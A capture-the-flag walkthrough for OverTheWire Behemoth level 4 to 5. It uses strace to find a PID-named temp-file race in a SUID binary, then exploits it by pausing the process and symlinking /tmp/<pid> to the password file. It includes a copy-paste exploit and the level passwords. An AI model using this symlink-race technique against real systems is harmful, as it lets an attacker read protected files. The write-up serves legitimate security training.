---
title: "OverTheWire Behemoth — Level 4 → 5"
description: "A full step-by-step detailed write-up for OverTheWire Behemoth Level 4 → 5."
pubDate: "2024-09-17"
slug: "overTheWire-Behemoth-Level-4-to-5"
category: "Pwn"
series: "behemoth"
seriesOrder: 5
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "race-condition", "suid", "ltrace-strace", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth5.html"
comments: true
readingTime: 2
---

## Login

Log in as **behemoth4** using the password you obtained from Level 3 → 4.

```bash
ssh behemoth4@behemoth.labs.overthewire.org -p 2221
# password: ietheishei
````

---

## Task

The binary **`/behemoth/behemoth4`** creates a temporary file named after its own **PID** in `/tmp/`, then re-opens it.
If that file doesn’t exist, the program fails.
We can exploit this with a **race condition**: pause the program, replace `/tmp/<pid>` with a symlink to the password file, then let it continue.

---

## A little bit of Theory

* **PID**: every process on Linux has a unique process ID. `$!` expands to the PID of the last background job.
* **Race condition**: a flaw where program behavior depends on exact timing. If attacker can pause or delay, they can swap resources at the right moment.
* **Symlink attack**: creating a symbolic link `/tmp/<pid>` → `/etc/behemoth_pass/behemoth5`. When program re-opens `/tmp/<pid>`, it actually opens the password file.
* **Signals**:

  * `kill -STOP <pid>` pauses a process (like Ctrl+Z).
  * `kill -CONT <pid>` resumes it.

---

## Solution

### 1. Run the binary normally

```bash
cd /behemoth
./behemoth4
```

It exits immediately with no output. Suspicious.
Let’s trace syscalls:

```bash
strace ./behemoth4
```

Key lines:

```
open("/tmp/18680", O_WRONLY|O_CREAT|O_TRUNC, 0600) = 3
close(3)
open("/tmp/18680", O_RDONLY) = -1 ENOENT (No such file or directory)
```

**Explanation:** The program:

1. Creates `/tmp/<pid>`
2. Closes it
3. Immediately re-opens it → file missing!
   That’s our race condition.

---

### 2. Run in background to capture PID

```bash
/behemoth/behemoth4 &
PID=$!
```

* `&` → run program in background.
* `$!` → stores PID of last background command.

Check:

```bash
echo $PID
# e.g. 19283
```

---

### 3. Pause the process

```bash
kill -STOP $PID
```

Program is now frozen right after creating `/tmp/$PID`.

---

### 4. Create symlink

Replace the expected temp file with a symlink to the real password file:

```bash
ln -s /etc/behemoth_pass/behemoth5 /tmp/$PID
```

Now `/tmp/19283` actually points to `/etc/behemoth_pass/behemoth5`.

---

### 5. Resume process

```bash
kill -CONT $PID
```

When the program continues, it opens `/tmp/$PID` again. Because it’s now a symlink, it reveals the next password:

```
aizeeshing
```

---

## Password

```
aizeeshing
```

---

## Troubleshooting

* **Process ends too fast** → Make sure to pause quickly (`kill -STOP`) or run it in background immediately.
* **Wrong symlink** → Verify `$PID` matches filename in `/tmp`.
* **Permission denied** → Only symlink inside `/tmp` is allowed.
* **Didn’t print password** → Retry; race exploits are timing-sensitive.

---

## Copy-paste quick run

```bash
ssh behemoth4@behemoth.labs.overthewire.org -p 2221

/behemoth/behemoth4 &
PID=$!
kill -STOP $PID
ln -s /etc/behemoth_pass/behemoth5 /tmp/$PID
kill -CONT $PID
```

---

**Congrats 🎉** You exploited a race condition with PID-based temp files and used a symlink to read the next password. Welcome to **behemoth5**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
